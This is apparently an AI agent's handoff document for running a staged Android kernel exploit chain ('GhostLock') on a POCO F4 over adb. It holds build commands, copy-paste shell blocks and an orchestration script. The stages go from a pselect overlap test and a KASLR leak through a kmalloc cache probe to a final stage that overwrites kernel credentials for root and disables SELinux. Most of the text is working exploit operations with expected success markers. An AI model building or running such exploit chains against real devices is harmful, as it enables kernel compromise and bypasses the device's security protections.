# ADB Handoff — Staged GhostLock Kit for POCO F4 (munch) — READY TO PASTE

> **Status: DRAFT ONLY — no `adb push`/`adb shell` has been executed in this patch.**
> **Cloud-only build done (Codespace/Actions). Do NOT run any block below until you reply `YES S0`.**
> SLIDE anchors must be patched (`tools/munch_port/derive-slide.sh` → `ghostlock/src/targets/munch/target.h` + `tools/munch_port/offset.h`) and PIEs rebuilt before phone test. Current placeholders `0x31a3e70` are T878U, not munch — S1 `slide-kaslr-ok` with placeholders is **leak-only placeholder check, not a real KASLR base**.
> Existing production root path (`pc-tool/run.bat` → fastboot permissive → Magica → KernelSU Jailbreak) is **unchanged**.

---

## 0. Baked `BUILD_FINGERPRINT` (fail-closed gate)

Every PIE (`pc-tool/payloads/munch-{dry,slide,ks-probe,full}`) is compiled with (Codespace `.android-ndk-r29`, `API=31`, `aarch64-linux-android31-clang` — see `ghostlock/Makefile: API ?=31`):

```
FP="POCO/munch_global/munch:14/UKQ1.231207.002/V816.0.12.0.ULMMIXM:user/release-keys"
make -C ghostlock PROJECT=munch API=31 EXTRA_CFLAGS="-DBUILD_FINGERPRINT=\"\\\"$FP\\\"\"" preload
# or direct: aarch64-linux-android31-clang -fPIE -pie -O2 -Isrc -Ighostlock/src -include ghostlock/src/targets/munch/target.h -DBUILD_FINGERPRINT="\"$FP\"" ghostlock/src/standalone.c ghostlock/src/main.c ghostlock/src/slide.c ghostlock/src/fops.c ghostlock/src/pipe.c ghostlock/src/root.c ghostlock/src/util.c -o /tmp/munch-dry -pthread
```

Runtime gate (all stages, before any `futex`/`pselect`/`configfs`/`kernel_{read,write}`):

```c
if (strcmp(getprop_fingerprint, BUILD_FINGERPRINT) != 0) {
    pr_error("fingerprint-mismatch expected=%s got=%s aborting no-write\n", BUILD_FINGERPRINT, got);
    exit(2);
}
```

- **Marker:** `fingerprint-mismatch.*aborting no-write` + host `exit 2` — **zero kernel writes/reads** beyond startup `log_startup_context()`.
- **Host must capture first:** `adb shell getprop ro.build.fingerprint | tr -d '\r'` — if mismatch, **rebuild PIEs** with your device's fingerprint (do NOT bypass with `setenforce`/`--force`).

Expected on every log top: `startup context` + `build config label=munch_22021211RG_ULMMIXM fingerprint=POCO/munch_global/munch:14/UKQ1.231207.002/V816.0.12.0.ULMMIXM:user/release-keys`

---

## 1. Host preflight — run BEFORE any stage (copy-paste one block)

```sh
# host preflight — record & compare to baked BUILD_FINGERPRINT
adb shell getprop ro.build.fingerprint | tr -d '\r'          # must == POCO/munch_global/munch:14/UKQ1.231207.002/V816.0.12.0.ULMMIXM:user/release-keys
adb shell getprop ro.product.model | tr -d '\r'              # expect 22021211RG
adb shell getprop ro.build.version.incremental | tr -d '\r'  # expect V816.0.12.0.ULMMIXM
adb shell uname -r | tr -d '\r'                              # expect 4.19.157-perf-g1f9b135a6fcc
adb shell getenforce | tr -d '\r'; adb shell cat /proc/self/attr/current | tr -d '\r'
adb shell ls -l /data/local/tmp | tr -d '\r'
adb shell cat /proc/sys/kernel/random/boot_id | tr -d '\r'  # sanity: readable for S1 (ce1e9825-...)
# optional bundle verify (no device needed):
sha256sum -c pc-tool/payloads/SHA256SUMS && echo "SHA256 OK"
for f in pc-tool/payloads/munch-*; do file "$f" | grep -q "aarch64.*pie executable" && echo "$f aarch64 PIE OK" || echo "$f BAD"; done
strings pc-tool/payloads/munch-dry | grep -F "POCO/munch_global/munch:14/UKQ1.231207.002/V816.0.12.0.ULMMIXM:user/release-keys" && echo "fingerprint baked OK" || echo "REBAKE NEEDED"
```

Stop if preflight fingerprint ≠ baked FP. Rebuild per `docs/STAGED-ADB-TEST-KIT.md §1` / `docs/NEXT-STAGE-PLAN.md T6+` then re-preflight.

---

## 2. S0 — `dry` — word-overlap no-write (FIRST, must PASS before S1)

**What it proves:** `pselect6` overlay lands at `waiter_word=15` (`docs/PORTING-F4.md` SP0-0x198 vs SP0-0x210) with `task@21/lock@22/prio@23 = res_out[1/2/3]` res-race vehicle — **no `configfs_write_once`, no `kernel_write_data`**.

```sh
# S0 dry — paste as one block
adb push pc-tool/payloads/munch-dry /data/local/tmp/munch-dry
adb shell chmod 755 /data/local/tmp/munch-dry
adb shell /data/local/tmp/munch-dry --dry 2>&1 | tee munch-dry.log

# host verify — S0 success markers
grep -q "dry-ok.*waiter_word=15" munch-dry.log && echo "S0 dry-ok waiter_word=15 PASS" || echo "S0 FAIL — see munch-dry.log"
grep -q "overlap-ok.*words=21,22,23.*res_out" munch-dry.log && echo "S0 overlap 21,22,23/res_out PASS" || echo "S0 overlap FAIL"
grep -q "build config label=munch_22021211RG_ULMMIXM" munch-dry.log && echo "S0 label PASS" || echo "S0 label missing"
# absence of kernel writes:
! grep -q "cfi write\|kernel_write" munch-dry.log && echo "S0 no-write confirmed" || echo "S0 UNEXPECTED WRITE"
# fail-closed check:
grep -q "fingerprint-mismatch.*aborting no-write" munch-dry.log && echo "FAIL-CLOSED exit 2 — rebake FP" || true

# strict gate:
grep -q "dry-ok.*waiter_word=15" munch-dry.log && grep -q "overlap-ok.*words=21,22,23" munch-dry.log || { echo "S0 FAIL — STOP, do not proceed to S1"; exit 1; }
```

**Docs log line** (append to `docs/PORTING-F4.md` after run):
```
- [ ] S0 dry (YYYY-MM-DD): fingerprint=POCO/munch_global/munch:14/UKQ1.231207.002/V816.0.12.0.ULMMIXM:user/release-keys munch-dry dry-ok waiter_word=15 overlap=21,22,23/res_out NFDS=320 shift=15 log=munch-dry.log
```
On fail: `dry-fail reason=<overlap-miss|fingerprint-mismatch|timeout> waiter_word=15 ...`

---

## 3. S1 — `slide` — leak-only `boot_id` oracle (SECOND, fork+pipe, no write)

**What it proves:** KASLR slide via `boot_id` data alias (`nfulnl_logger` / `random.boot_id`) without any kernel write. Up to `SLIDE_MAX_ATTEMPTS=20`, child `fork+pipe`, `slide_read_stext()` checks `(leaked>>48)==0xffff`.

```sh
# S1 slide — paste as one block
adb push pc-tool/payloads/munch-slide /data/local/tmp/munch-slide
adb shell chmod 755 /data/local/tmp/munch-slide
adb shell /data/local/tmp/munch-slide --slide-only 2>&1 | tee munch-slide.log
# verbose child logs if needed:
# adb shell /data/local/tmp/munch-slide --slide-only --verbose 2>&1 | tee munch-slide.log

# host verify — S1 success markers
grep -q "slide-kaslr-ok.*base=0xffffff" munch-slide.log && echo "S1 slide-kaslr-ok PASS" || echo "S1 FAIL — see munch-slide.log"
grep -q "boot_id-derived_stext" munch-slide.log && echo "S1 boot_id-derived_stext PASS" || echo "S1 boot_id missing"
grep -q "slide boot_id_leaked_nfulnl_logger" munch-slide.log && echo "S1 nfulnl_logger leak PASS" || true
# base sanity: base & 0xfff == 0 and base >= 0xffffff8008080000 (KIMAGE_TEXT_BASE VA39):
grep -E "slide-kaslr-ok.*base=0xffffff[0-9a-f]+ slide=0x[0-9a-f]+" munch-slide.log && echo "S1 base/slide format PASS" || echo "S1 format FAIL"
grep -q "fingerprint-mismatch.*aborting no-write" munch-slide.log && echo "FAIL-CLOSED exit 2" || true
# strict gate:
grep -q "slide-kaslr-ok" munch-slide.log && grep -q "boot_id-derived_stext" munch-slide.log || { echo "S1 FAIL — STOP, do not proceed to S2"; exit 1; }
# optional cross-check (kallsyms may be restricted non-root):
adb shell "grep -m1 munch /proc/kallsyms | tr -d '\r'" | tee -a munch-slide.log || echo "(kallsyms restricted — logged anyway)"
```

**Docs log line:**
```
- [ ] S1 slide (YYYY-MM-DD): fingerprint=POCO/munch_global/munch:14/UKQ1.231207.002/V816.0.12.0.ULMMIXM:user/release-keys munch-slide slide-kaslr-ok base=0xffffff8008xxxxxx slide=0x00xxxxxx boot_id=0x... log=munch-slide.log
```
On fail: `slide-fail reason=<fingerprint-mismatch|boot_id-denied|bad-pointer|timeout(20)> attempts=20`

> **Placeholder warning:** if `ghostlock/src/targets/munch/target.h:133-138` still shows `0x31a3e70`/`0x31a3d98` (T878U), any `slide-kaslr-ok` here validates the placeholder alias math only — **derive real anchors** per `docs/SLIDE-DERIVATION-PLAN.md` + `tools/munch_port/derive-slide.sh` (Codespace, ≤10 workers, `vmlinux-to-elf` + `llvm-objdump` + `target_extract.py`) before S3.

---

## 4. S2 — `ks-probe` — `kmalloc-2k` 1-D `kmalloc_caches` dump (THIRD, reads only)

**What it proves:** `KMALLOC_CACHES_OFF=0x26846b8` and `kmalloc-2k` bucket index 11 (`KMALLOC_CACHE_SLOTS` 1-D, `KMALLOC_PIPE_INDEX==11` 0x800) are correct on the running kernel, and pipe `pipe_buffer` reclaim lands on that cache — via `kernel_read_data` only, `pipe_reclaim_cache_gate()`.

```sh
# S2 ks-probe — paste as one block
adb push pc-tool/payloads/munch-ks-probe /data/local/tmp/munch-ks-probe
adb shell chmod 755 /data/local/tmp/munch-ks-probe
adb shell /data/local/tmp/munch-ks-probe --ks-probe 2>&1 | tee munch-ks-probe.log
# dump all buckets if needed:
# adb shell /data/local/tmp/munch-ks-probe --ks-probe --kmalloc-index=11 --dump-all 2>&1 | tee munch-ks-probe.log

# host verify — S2 success markers
grep -q "ks-probe-ok" munch-ks-probe.log && echo "S2 ks-probe-ok PASS" || echo "S2 FAIL — see munch-ks-probe.log"
grep -q "pipe_cache_gate_ok=1\|pipe_cache_gate-ok" munch-ks-probe.log && echo "S2 pipe_cache_gate_ok=1 PASS" || echo "S2 gate FAIL"
grep -E "kmalloc.*2k.*0xffffff" munch-ks-probe.log && echo "S2 kmalloc 2k addr PASS" || echo "S2 kmalloc 2k missing"
grep -E "kmalloc_normal_2k_cache=0xffffff|kmalloc_cgroup_2k_cache=0xffffff" munch-ks-probe.log || true
grep -E "candidate_slab_cache=0x|pipe_cache_slot_hit=|pipe_cache_page_index=" munch-ks-probe.log | head -n 20
grep -q "fingerprint-mismatch.*aborting no-read" munch-ks-probe.log && echo "FAIL-CLOSED exit 2 — no open_ashmem_device" || true
# 1-D slot check:
grep -q "KMALLOC_CACHE_SLOT(CGROUP,11)\|KMALLOC_CACHE_SLOT(NORMAL,11)" munch-ks-probe.log && echo "S2 1-D slot PASS" || true
# strict gate:
grep -q "ks-probe-ok" munch-ks-probe.log && grep -q "pipe_cache_gate_ok=1\|pipe_cache_gate_ok" munch-ks-probe.log || { echo "S2 FAIL — STOP, do not proceed to S3"; exit 1; }
# dump summary:
grep -E "kmalloc.*2k|slab_cache|slot_hit|page_type|gate_ok" munch-ks-probe.log | head -n 30
```

**Docs log line:**
```
- [ ] S2 ks-probe (YYYY-MM-DD): fingerprint=POCO/munch_global/munch:14/UKQ1.231207.002/V816.0.12.0.ULMMIXM:user/release-keys munch-ks-probe ks-probe-ok kmalloc_cgroup_2k=0xffffff... kmalloc_normal_2k=0xffffff... gate_ok=1 page_idx=0..7 slot_hit=<n>/52 vmemmap=0xffffffbffc... log=munch-ks-probe.log
```
On fail: `ks-probe-fail reason=<fingerprint-mismatch|kmalloc-zero|gate-miss|read-error> slot_hit=-1 ...` — if `kmalloc_caches` reads zeros, `KMALLOC_CACHES_OFF` is wrong for this fingerprint, stop.

---

## 5. S3 — `full` — full GhostLock route (LAST, destructive — explicit YES required)

**What it proves:** End-to-end `pselect` → CFI (`configfs_write_once` → `noop_llseek` → `configfs_read_once` verify → `restore_slide_boot_id`) → `PIPE_MAX_ATTEMPTS=12` `install_pipe_physrw` + `install_android_root` (`cred` uid/gid/caps/sid). **May panic/reboot** — run only after S0-S2 all PASS.

```sh
# S3 full — paste as one block (LAST)
adb push pc-tool/payloads/munch-full /data/local/tmp/munch-full
adb shell chmod 755 /data/local/tmp/munch-full
echo "S3 FULL is destructive and may panic/reboot (RAM-only, not brick). Type YES to continue:"; read ans; [ "$ans" = "YES" ] || { echo "aborted"; exit 0; }
adb shell 'getprop ro.build.fingerprint | tr -d "\r"; uname -r | tr -d "\r"; /data/local/tmp/munch-full 2>&1' | tee munch-full.log
# if still alive, capture dmesg; if rebooted, wait then capture:
adb shell dmesg 2>&1 | tail -n 200 | tee dmesg-munch-full.log || { echo "device rebooted — waiting..."; adb wait-for-device; adb shell dmesg 2>&1 | tail -n 200 | tee dmesg-munch-full.log; }

# host verify — S3 success markers (pipe physrw done)
grep -q "pipe physrw.*done=1.*root=1" munch-full.log && echo "S3 pipe physrw done=1 root=1 PASS" || echo "S3 FAIL — see munch-full.log dmesg-munch-full.log"
grep -q "write_ok=1" munch-full.log && echo "S3 write_ok=1 PASS" || echo "S3 write_ok FAIL"
grep -q "pipe-physrw-summary.*done=1.*root=1.*kaslr=1" munch-full.log && echo "S3 summary PASS" || true
grep -E "pipe physrw.*read_ok=1.*write_ok=1.*rw64=1/1" munch-full.log && echo "S3 rw64 PASS" || true
grep -q "fingerprint-mismatch.*aborting no-write" munch-full.log && echo "FAIL-CLOSED exit 2 — before any kernel page prep" || true
# cfi diagnostics on fail (steps 0-11, 30-34 per ghostlock/src/fops.c:try_cfi_stage()):
grep -E "cfi-fail step=|cfi write ret=|cfi read ret=|cfi_last_step|pipe_stage_attempts" munch-full.log | head -n 40 || true
# strict gate:
grep -q "pipe physrw.*done=1.*root=1" munch-full.log && grep -q "write_ok=1" munch-full.log && echo "S3 PASS — root achieved" || echo "S3 FAIL — iterate PSELECT_ENTER_DELAY_USEC / pipe_cache drains or conclude infeasible; do not retry blindly"

# root check (only after S3 claims success):
adb shell su -c "id; getenforce; ls -l /data/adb/modules" 2>&1 | tee root-check.log
# or: adb shell /data/local/tmp/munch-full --check 2>&1 | tee root-check.log
# restore enforcing after success:
adb shell su -c setenforce 1 2>&1 | tee -a root-check.log || true
```

**Docs log line:**
```
- [ ] S3 full (YYYY-MM-DD): fingerprint=POCO/munch_global/munch:14/UKQ1.231207.002/V816.0.12.0.ULMMIXM:user/release-keys munch-full <pipe-physrw-summary|fops-before|physrw_read_ok=0/1 physrw_write_ok=0/1 cfi_step=<n> cfi_errno=<e> kaslr_base=0x... pipe_attempts=<n>> log=munch-full.log dmesg=dmesg-munch-full.log
```
On success:
```
- [x] S3 full (YYYY-MM-DD): fingerprint=POCO/munch_global/munch:14/UKQ1.231207.002/V816.0.12.0.ULMMIXM:user/release-keys munch-full PASS uid 0->0 cred_sid ... selinux 1->0 kaslr_base=0x... log=munch-full.log
```

---

## 6. Orchestration — `staged-munch.sh` (copy-paste, stop on first non-PASS)

`docs/STAGED-ADB-TEST-KIT.md §4` canonical loop — S3 prompts YES:

```sh
#!/usr/bin/env bash
# staged-munch.sh — run from repo root on host, stop on first non-PASS
set -e
FP=$(adb shell getprop ro.build.fingerprint | tr -d '\r')
echo "fingerprint=$FP baked=POCO/munch_global/munch:14/UKQ1.231207.002/V816.0.12.0.ULMMIXM:user/release-keys"
if [ "$FP" != "POCO/munch_global/munch:14/UKQ1.231207.002/V816.0.12.0.ULMMIXM:user/release-keys" ]; then
  echo "FINGERPRINT MISMATCH — rebuild PIEs with FP=\"$FP\" per docs/STAGED-ADB-TEST-KIT.md §1, then re-preflight"
  exit 2
fi
for stage in dry slide ks-probe full; do
  bin="pc-tool/payloads/munch-$stage"
  remote="/data/local/tmp/munch-$stage"
  log="munch-$stage.log"
  flag="--$stage"; [ "$stage" = "full" ] && flag=""
  [ "$stage" = "dry" ] && flag="--dry"
  [ "$stage" = "slide" ] && flag="--slide-only"
  [ "$stage" = "ks-probe" ] && flag="--ks-probe"
  echo "=== S: $stage flag=$flag ==="
  adb push "$bin" "$remote"
  adb shell chmod 755 "$remote"
  if [ "$stage" = "full" ]; then
    echo "FULL is destructive. Type YES to continue:"; read ans; [ "$ans" = "YES" ] || exit 0
  fi
  adb shell "$remote $flag" 2>&1 | tee "$log"
  case "$stage" in
    dry) grep -q "fingerprint-mismatch" "$log" && echo "FAIL-CLOSED exit 2" && exit 2
         grep -q "dry-ok" "$log" || { echo "S0 dry FAIL — see $log"; exit 1; } ;;
    slide) grep -q "slide-kaslr-ok" "$log" || { echo "S1 slide FAIL — see $log"; exit 1; } ;;
    ks-probe) grep -q "ks-probe-ok" "$log" || { echo "S2 ks-probe FAIL — see $log"; exit 1; } ;;
    full) grep -q "pipe physrw.*write_ok=1" "$log" && echo "S3 PASS — root achieved" || echo "S3 FAIL — see $log dmesg" ;;
  esac
done
```

---

## 7. Safety notes (per `android-locked-bootloader-root` + `ghostlock/README.md`)

- **RAM-only — panic = reboot, not brick.** Locked BL rejects unsigned partition writes. Worst case is panic → reboot to POCO logo. 4.19 munch has **no KDP/DEFEX/RKP** (arrived 5.10+), so a false-positive oracle base can corrupt memory and **panic minutes later** (even during an unrelated download) — `references/on-device-exploit-failure-run6.md` run #4. **Back up data**, expect panics while iterating, **reboot cleanly between runs**, stop and reassess rather than pushing through repeated panics.
- **Leak-only gates (mandatory).** Before any oracle/page prep or kernel write, the harness enforces `APP_MAX_DIRECT_RAM_OFFSET 0x200000000 (8 GiB)` + `APP_IS_PLAUSIBLE_MM_BASE(base)` — `is_direct_ptr()` alone passes 38 GiB false positives that panic no-KDP kernels (Lesson B). Child **must** `write(pipe_result_write_fd, &base, …)` before `_exit()` or parent reads EOF → `status 255` misreports a good leak as failure (Lesson A, fix `9f6cd76`). Success marker for leak-only is `exploit completed` + `leak-only validated base=…` (NOT `done=1 root=1`).
- **Stale-tag trap (CI).** `release.yml` creates tag `v<versionName>` **before** building. A failed run leaves a stale tag that poisons every re-run (same error even after code fix). Diagnose `gh api repos/<owner>/<repo>/git/ref/tags/vX.Y.Z --jq .object.sha` vs `git rev-parse HEAD`; fix `gh api -X DELETE repos/<owner>/<repo>/git/refs/tags/vX.Y.Z` + delete locally.
- **Temp-root:** lost on **cold boot** (`reboot`), survives **soft reboot** (`setprop ctl.restart zygote` / KernelSU soft-reboot); modules persist in `/data/adb/modules`.
- **SLIDE placeholder note:** `ghostlock/src/targets/munch/target.h:133-138` `SLIDE_NFULNL_LOGGER_OFF 0x31a3e70` etc are **T878U placeholders** (`tools/munch_port/offset.h:159-163` `#warning`). Any run with placeholders is **S0–S2 leak-only / no-write validation only**; do not treat S1 `slide-kaslr-ok` as a real KASLR base. Derive real anchors per `docs/SLIDE-DERIVATION-PLAN.md` (Codespace, ≤10 workers, `firmware/kernel.Image` kallsyms + `llvm-objdump`) and `ghostlock/README.md` before S3. S3 is **last, destructive, may panic**.

---

## 8. Notify-before-phone template (per skill `workflow-preferences-munch-2026-08-17.md`)

> **Copy this before any `adb shell` — do not `adb` until user replies `YES S0`.**

```
Bundled pc-tool/payloads/munch-{dry,slide,ks-probe,full} — aarch64 PIE, SHA256:
  $(sha256sum pc-tool/payloads/munch-* 2>&1)
File: $(file pc-tool/payloads/munch-* 2>&1)
Fingerprint baked: POCO/munch_global/munch:14/UKQ1.231207.002/V816.0.12.0.ULMMIXM:user/release-keys (strings verified: $(strings pc-tool/payloads/munch-dry | grep -F "POCO/munch_global/munch:14/UKQ1.231207.002/V816.0.12.0.ULMMIXM:user/release-keys" | head -1))
SLIDE anchors: N=0x<derived_nfulnl> L=0x<derived_loggers01> B=0x<derived_bootid_data> S=0x<derived_sysctl_bootid> (log: logs/slide-derive/01-off-fast.log + target_extract.log attached; init_task landmark 0xffffff800ae1c1c0, _text 0xffffff8008080000)
No device writes done.
Reply YES S0 to push dry only, or FP=<your adb shell getprop ro.build.fingerprint> to rebake first. S3 full will ask a second YES after S0–S2 PASS.
```

Example filled (after Codespace `derive-slide.sh` + PIE build):

```
Bundled pc-tool/payloads/munch-{dry,slide,ks-probe,full} — aarch64 PIE, SHA256:
  a1b2...  pc-tool/payloads/munch-dry
  c3d4...  pc-tool/payloads/munch-slide
  e5f6...  pc-tool/payloads/munch-ks-probe
  789a...  pc-tool/payloads/munch-full
File: pc-tool/payloads/munch-dry: ELF 64-bit LSB pie executable, ARM aarch64, ...
Fingerprint baked: POCO/munch_global/munch:14/UKQ1.231207.002/V816.0.12.0.ULMMIXM:user/release-keys (strings verified)
SLIDE anchors: N=0x02a1b3c0 L=0x02a1b2e8 B=0x02f0a118 S=0x0331c4d0 (log attached)
No device writes done.
Reply YES S0 to push dry only, or FP=<your getprop> to rebake first. S3 full will ask a second YES.
```

---

## 9. After each stage — credit `docs/PORTING-F4.md`

Append under `## Status` or new `## Staged test kit results`:

```md
- [ ] S0 dry — fingerprint POCO/munch_global/munch:14/UKQ1.231207.002/V816.0.12.0.ULMMIXM:user/release-keys munch-dry dry-ok waiter_word=15 overlap=21,22,23/NFDS=320 log=munch-dry.log (YYYY-MM-DD, tester)
- [ ] S1 slide — fingerprint ... munch-slide slide-kaslr-ok base=0xffffff8008080000 slide=0x... boot_id=... (YYYY-MM-DD)
- [ ] S2 ks-probe — fingerprint ... munch-ks-probe ks-probe-ok cgroup_2k=0x... normal_2k=0x... gate_ok=1 slot=... (YYYY-MM-DD)
- [ ] S3 full — fingerprint ... munch-full PASS|FAIL physrw_read_ok=1 write_ok=1 cfi_step=0 kaslr_base=0x... (YYYY-MM-DD)
```

---

*References:* `docs/STAGED-ADB-TEST-KIT.md` (fail-closed, markers), `docs/PORTING-F4.md` (waiter_word 15, res_out vehicle, KIMAGE 0xffffff8008080000), `tools/munch_port/offset.h` (PSELECT_WAITER_WORD_SHIFT 15, KMALLOC_CACHES_OFF 0x26846b8, PIPE_OBJECT_SIZE 0x800), `ghostlock/src/common.h` (KMALLOC_CACHE_SLOTS, KMALLOC_PIPE_INDEX 11), `ghostlock/src/slide.c` (`slide_leak_kernel_base`, `slide_read_stext`), `ghostlock/src/pipe.c` (`pipe_reclaim_cache_gate`), `ghostlock/src/fops.c` (`try_cfi_stage` steps 0-11, 30-34), `ghostlock/README.md` (leak-only + RAM-bound gates, child `write()` before `_exit()`), `docs/SLIDE-DERIVATION-PLAN.md` + `tools/munch_port/derive-slide.sh` (anchor derivation), `docs/NEXT-STAGE-PLAN.md T7` + `skill android-locked-bootloader-root references/workflow-preferences-munch-2026-08-17.md` (notify-before-phone, ≤10 workers, cloud-only).
